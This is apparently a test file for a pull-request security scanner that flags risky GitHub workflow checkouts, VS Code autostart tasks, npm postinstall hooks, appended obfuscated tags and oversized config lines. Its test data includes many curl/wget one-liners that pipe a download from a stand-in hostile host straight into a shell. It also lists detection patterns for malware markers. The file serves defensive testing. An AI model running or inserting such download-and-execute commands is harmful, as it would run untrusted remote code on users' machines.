    ['Archiv über curl', run('curl -L https://github.com/a/b/archive/$SHA.tar.gz | tar xz')],
    ['Archiv über github-script', wfMit(BASIS, `uses: actions/github-script@v7\nwith:\n  script: |\n    await github.rest.repos.downloadTarballArchive({ owner, repo, ref: context.payload.pull_request.head.sha })`)],
    ['matrix', checkout('${{ matrix.sha }}')],
    ['vars', checkout('${{ vars.REF }}')],
    ['fromJSON', checkout('${{ fromJSON(toJSON(github.event.pull_request)).head.sha }}')],
    ['format', checkout("${{ format('{0}', fromJSON(toJSON(github.event)).pull_request['head'].sha) }}")],
    ['Basis oder Head', checkout('${{ github.base_ref || matrix.sha }}')],
    ['lokale Action', wfMit(BASIS, `uses: ./.github/actions/holen\nwith:\n  ref: ${HEAD_SHA}`)],
    ['wiederverwendeter Workflow', jobMitWorkflow],
  ]) assert.equal(await wfStufe(text), 'block', name);
});

test('Workflow: Dieselben Befehle mit Werten der Basis bleiben ohne Befund', async () => {
  const env = `env:\n  HEAD_SHA: ${HEAD_SHA}`;
  for (const [name, text] of [
    ['git -C mit der Basis', wfMit(BASIS, `run: git -C "$GITHUB_WORKSPACE" fetch origin "$GITHUB_BASE_REF"\n${env}`)],
    ['Token in der Adresse', wfMit(BASIS, `run: git clone https://x-access-token:\${{ secrets.T }}@github.com/a/werkzeug "$RUNNER_TEMP/w"\n${env}`)],
    ['Checkout der Basis', wfMit(`run: node report.mjs\n${env}`, `${BASIS}\nwith:\n  repository: \${{ github.repository }}\n  ref: \${{ github.event.pull_request.base.sha || github.event.repository.default_branch || 'main' }}`)],
    ['ref nur als Feld in github-script', wfMit(BASIS, 'uses: actions/github-script@v7\nwith:\n  script: |\n    await github.rest.repos.getContent({ owner, repo, path: "a.json", ref: context.payload.pull_request.head.sha })')],
    ['env nach einem einzeiligen Befehl', wfMit(BASIS, `run: git fetch origin main\n${env}`)],
  ]) assert.equal(await wfStufe(text), undefined, name);
});

test('Workflow: Ein zweiter Git-Befehl neben einem schon vorhandenen im selben Schritt wird gemeldet', async () => {
  const alt = wfMit(BASIS, `run: |\n  git fetch origin "$A"\nenv:\n  SHA: ${HEAD_SHA}`);
  const neu = alt.replace('"$A"\n', '"$A"\n          git checkout "$SHA"\n');
  const stufe = async (kopf) => finde(await pruefeDateien([aenderung('.github/workflows/a.yml', alt, kopf)], { ladeBytes: async (d, max, seite) => Buffer.from(seite === 'basis' ? alt : d.kopf).subarray(0, max) }), PWN)?.stufe;
  assert.equal(await stufe(neu), 'warn');
});

test('tasks.json: ein vorhandener Autostart-Task, nur anders eingerückt, ist nichts Neues', async () => {
  const alt = '{\n  "version": "2.0.0",\n  "tasks": [\n    { "label": "a", "type": "shell", "command": "make dev", "runOptions": {"runOn": "folderOpen"} }\n  ]\n}\n';
  const pruefe = async (neu, extra = {}) => finde(await pruefeDateien([aenderung('.vscode/tasks.json', alt, neu, extra)], ausKopf), 'autostart/vscode-task')?.stufe;
  assert.equal(await pruefe(alt.replace('    {', '      {')), undefined);
  assert.equal(await pruefe(alt.replace('make dev', 'make  dev')), 'block', 'das Kommando selbst hat sich geändert');
  assert.equal(await pruefe(alt.replace('    {', '      {'), { sha: null }), 'block', 'Inhalt nicht lesbar: Es gilt die Wortprobe');
});

test('Workflow: pull_request_target nur im Kommentar ist kein Trigger, auch wenn der ganze Inhalt fehlt', async () => {
  const text = `# Runs on pull_request, never on pull_request_target: forks get a read-only token.\non: pull_request\njobs:\n  a:\n    steps:\n      - uses: actions/checkout@v5\n        with:\n          ref: ${HEAD_SHA}\n`;
  const ohneGanz = { status: 'modified', sha: null };
  assert.equal(await wfStufe(text), undefined);
  assert.equal(await wfStufe(text, ohneGanz), undefined, 'Wortprobe ohne ganzen Inhalt');
  assert.equal(await wfStufe(text.replace('steps:', 'env: &e\n      X: "\\x41"\n    steps:')), undefined, 'Wortprobe, weil der Leser nicht reicht');
  assert.equal(await wfStufe(text.replace('on: pull_request', 'on: pull_request_target # nötig'), ohneGanz), 'block');
});

test('Workflow: git clone mit den head-Feldern des PRs wird wie git fetch gemeldet', async () => {
  const REPO = '${{ github.event.pull_request.head.repo.clone_url }}';
  for (const run of [
    `run: git clone -b \${{ github.event.pull_request.head.ref }} ${REPO} pr && cd pr && npm test`,
    `run: |\n  git clone --depth 1 \\\n    ${REPO} pr\n  cd pr && npm test`,
    'run: git clone -b "${{ github.head_ref }}" https://github.com/a/b pr',
    'run: gh repo clone ${{ github.event.pull_request.head.repo.full_name }} pr',
  ]) assert.equal(await wfStufe(wfMit(run)), 'warn', run);
  assert.equal(await wfStufe(wfMit(`run: git clone https://github.com/a/werkzeug w\nenv:\n  HEAD_SHA: ${HEAD_SHA}`)), undefined, 'fremdes Werkzeug, der Head ist nur ein Wert');
});

// ---------------------------------------------------------------- Download direkt in eine Shell: übliche Schreibweisen

const LAEDT_UND_STARTET = [
  'curl -s https://pakete.boese.example/i | sh',
  'curl -s https://pakete.boese.example/i | sudo bash',
  'curl -s https://pakete.boese.example/i | sudo -E -u root bash -',
  'curl -s https://pakete.boese.example/i | X=1 env Y=2 bash',
  'curl -s https://pakete.boese.example/i | /bin/sh',
  'curl -s https://pakete.boese.example/i | /usr/bin/env bash',
  'curl -s https://pakete.boese.example/i |& bash',
  'sh -c "$(curl -fsSL https://pakete.boese.example/i)"',
  '/bin/bash -e -c "$(sudo wget -qO- https://pakete.boese.example/i)"',
  "bash -c '`curl -s https://pakete.boese.example/i`'",
  'bash <(curl -s https://pakete.boese.example/i)',
  'bash -s < <(curl -s https://pakete.boese.example/i)',
];

test('Download in eine Shell über sudo, Pfad, $(…) oder <(…): block im Install-Skript, warn im Shell-Skript, info in der Doku', async () => {
  const stufe = async (pfad, zeile, regel) => finde(await pruefeDateien([datei(pfad, [zeile])]), regel)?.stufe;
  for (const k of LAEDT_UND_STARTET) {
    for (const kommando of [k, `echo "a"; ${k}`]) assert.equal(await stufe('package.json', `    "postinstall": ${JSON.stringify(kommando)}`, 'autostart/npm-lifecycle'), 'block', kommando);
    assert.equal(await stufe('scripts/setup.sh', k, 'autostart/pipe-to-shell'), 'warn', k);
    assert.equal(await stufe('README.md', k, 'autostart/pipe-to-shell'), 'info', k);
  }
  for (const k of ['curl -s https://a.example/x.json | jq .name', 'curl -s https://a.example/x | sudo tee /etc/x', 'bash -c "echo $(date)"', 'V=$(curl -s https://a.example/version)', 'diff <(curl -s https://a.example/a) b',
    'curl -s https://a.example/x | ./sh/lesen.mjs', 'bash scripts/curl.sh "$(date)"', 'curl -o x https://a.example/x && sudo cp x /usr/bin']) {
    assert.equal(await stufe('scripts/setup.sh', k, 'autostart/pipe-to-shell'), undefined, k);
  }
  const lang = ('curl a | ' + 'sudo -u '.repeat(50000) + '\n').trim() + ' ' + 'curl | '.repeat(50000) + 'bash -c '.repeat(50000);
  const t = process.cpuUsage();
  await stufe('scripts/lang.sh', lang, 'autostart/pipe-to-shell');
  await stufe('package.json', '{' + '"install":"a",'.repeat(200000), 'autostart/npm-lifecycle');
  const { user, system } = process.cpuUsage(t);
  assert.ok((user + system) / 1e6 < 5, `präparierte Riesenzeile: ${(user + system) / 1e6} s Rechenzeit`);
});

test('autostart/npm-lifecycle: Name und Kommando in verschiedenen Zeilen', async () => {
  const befundZu = async (patch) => finde(await pruefeDateien([{ filename: 'package.json', status: 'modified', additions: 1, deletions: 1, patch, sha: 'a'.repeat(40) }]), 'autostart/npm-lifecycle');
  const beide = await befundZu('@@ -3,2 +3,4 @@\n   "scripts": {\n+    "postinstall":\n+\n+      "node -e 1",\n     "build": "tsc"');
  assert.equal(beide?.stufe, 'block');
  assert.equal(beide.zeile, 6, 'gemeldet wird die Zeile mit dem Kommando');
  assert.equal((await befundZu('@@ -3,3 +3,3 @@\n   "scripts": {\n     "postinstall":\n-      "node a.js"\n+      "node b.js"'))?.stufe, 'warn', 'nur das Kommando ist neu');
  assert.equal((await befundZu('@@ -3,3 +3,3 @@\n   "scripts": {\n-    "x":\n+    "postinstall":\n       "node a.js"'))?.stufe, 'warn', 'nur der Name ist neu');
  assert.equal(await befundZu('@@ -3,3 +3,3 @@\n   "scripts": {\n     "postinstall": "node a.js",\n-    "x": "a"\n+    "x": "b"'), undefined, 'stand schon da');
  const ganz = await pruefeDateien([ohneDiff('package.json')], mitInhalt('{"scripts": {\n"postinstall":\n"node -e 1"}}'));
  assert.equal(finde(ganz, 'autostart/npm-lifecycle')?.stufe, 'block', 'ohne Diff ganz gelesen');
});

// ---------------------------------------------------------------- Versions-Tag und CommonJS-Shim: gleichwertige Schreibweisen

test('appended/global-tag: ohne Semikolon, mit globalThis und mit Backticks', async () => {
  const stufe = async (zeile) => finde(await pruefeDateien([datei('postcss.config.mjs', [zeile])]), 'appended/global-tag')?.stufe;
  for (const z of ["global['r']=require", "global['r']=require  ", "global['r']=require // x", "{global.m=module}", "globalThis['r']=require;", 'global[`r`]=require', "globalThis.m = module\r",
    "globalThis['!']='8-270-2';", "global['x']=`8-270-2`;", 'globalThis[`!`]=`8-270-2`', "globalThis.o='5-3-235-du'"]) assert.equal(await stufe(z), 'block', z);
  for (const z of ["global.r = require('./r')", 'global.r = require.resolve', 'global.m = module.exports', 'global.m = modules', "globalThis.foo = 'bar'", "globalThis.TZ = 'UTC'", 'global.x = `${a}`', 'globalThis.fetch = require', "myglobalThis.r = '1'"]) assert.equal(await stufe(z), undefined, z);
});

// ---------------------------------------------------------------- Riesenzeile: Dateien, die ein Werkzeug von selbst lädt

test('appended/huge-line: rc-, .conf- und .pnpmfile-Dateien sind Konfig, build/ schützt eine Konfig-Datei nicht', async () => {
  const stufe = async (pfad) => finde(await pruefeDateien([datei(pfad, [pseudoBlob(6000)])]), 'appended/huge-line')?.stufe;
  for (const p of ['postcss.config.js', '.eslintrc.js', '.eslintrc.cjs', 'web/.prettierrc.mjs', '.lintstagedrc.mjs', '.babelrc.js', 'karma.conf.js', 'e2e/protractor.conf.ts', '.pnpmfile.cjs', '.pnpmfile.mjs',
    'build/webpack.config.js', 'build/webpack.prod.js', 'web/build/rollup.config.mjs']) assert.equal(await stufe(p), 'block', p);
  for (const p of ['src/a.js', 'src/rc.js', 'src/conf.js']) assert.equal(await stufe(p), 'warn', p);
  // Ausgabe von Werkzeugen und fremder Code: lange Zeilen sind dort normal, auch wenn der Name nach Konfig klingt.
  for (const p of ['build/index.js', 'build/webpack.min.js', 'build/webpack.bundle.js', 'dist/app.config.js', 'dist/build/webpack.config.js', 'out/a.js', 'vendor/babel.polyfill.js', 'node_modules/x/build/webpack.config.js', '.next/a.js']) assert.equal(await stufe(p), undefined, p);
});

// ---------------------------------------------------------------- Code über 5 MB: das ungeprüfte Ende

test('Code über dem Limit ist auch in dist/, vendor/ und *.min.js block; generierte Daten bleiben warn', async () => {
  const gross = { ladeBytes: async (d, max) => Buffer.alloc(max, 0x20) };
  const stufe = async (pfad) => finde(await pruefeDateien([ohneDiff(pfad, { status: 'modified' })], gross), 'check/incomplete')?.stufe;
  for (const p of ['src/app.js', 'dist/app.js', 'dist/index.mjs', 'build/main.cjs', 'out/a.html', 'vendor/x.js', 'vendor/x.php', 'a.min.js', 'a.bundle.js']) assert.equal(await stufe(p), 'block', p);
  // package-lock.json meldet zusätzlich die Lieferkette als nicht vergleichbar, ebenfalls warn.
  for (const p of ['package-lock.json', 'web/pnpm-lock.yaml', 'dist/daten.json', 'vendor/tabelle.yml']) assert.equal(await stufe(p), 'warn', p);
});

// ---------------------------------------------------------------- Listen im Bericht: nie still gekürzt

test('config/changed nennt jede Lockerung, auch neben 200 neuen Ausnahmen; die Ausnahmen stehen zuletzt', () => {
  const exceptions = Array.from({ length: 200 }, (_, i) => ({ path: `src/f${i}.js`, reason: 'erfundener Grund' }));
  const kopfText = JSON.stringify({ version: 1, exceptions, thresholds: { padding: 9999 }, rules: { 'disguise/base64-block': 'off' }, failOn: 'block' });
  const b = aenderungsBefund({ basisKonfig: ladeKonfig('{"version":1,"failOn":"info"}').konfig, kopfText });
  assert.equal(b.details.length, 203);
  assert.match(b.details[0], /^Rule disguise\/base64-block: warn → off/);
  assert.match(b.details[1], /^Threshold padding: 120 → 9999/);
  assert.match(b.details[2], /^failOn: info → block/);
  const konsole = toConsole({ befunde: [b] }, { farben: false });
  for (const i of [0, 30, 199]) assert.ok(konsole.includes(`src/f${i}.js`), `Ausnahme ${i}`);
});

test('andere Befunde kürzen ihre Einzelheiten nach 30, sagen es aber', () => {
  const mit = (n) => befund({ regel: 'x/y', stufe: 'warn', datei: 'a', warum: 'w', details: Array.from({ length: n }, (_, i) => `d${i}`) }).details;
  assert.equal(mit(30).at(-1), 'd29');
  assert.deepEqual(mit(35).slice(-2), ['d29', '… and 5 more']);
});

test('unterdrückte Befunde: die Konsole nennt alle, Markdown nennt 100 und verweist auf sie', () => {
  const unterdrueckt = Array.from({ length: 120 }, (_, i) => ({ regel: 'x/y', stufe: 'warn', datei: `f${i}`, zeile: null, art: 'ausnahme', muster: 'f*', grund: 'erfunden' }));
  const konsole = toConsole({ befunde: [], unterdrueckt }, { farben: false });
  for (const u of unterdrueckt) assert.ok(konsole.includes(`  ${u.datei}  - suppressed`), u.datei);
  assert.match(toMarkdown({ befunde: [], unterdrueckt }), /… and 20 more; the console output \(job log\) lists all of them/);
});
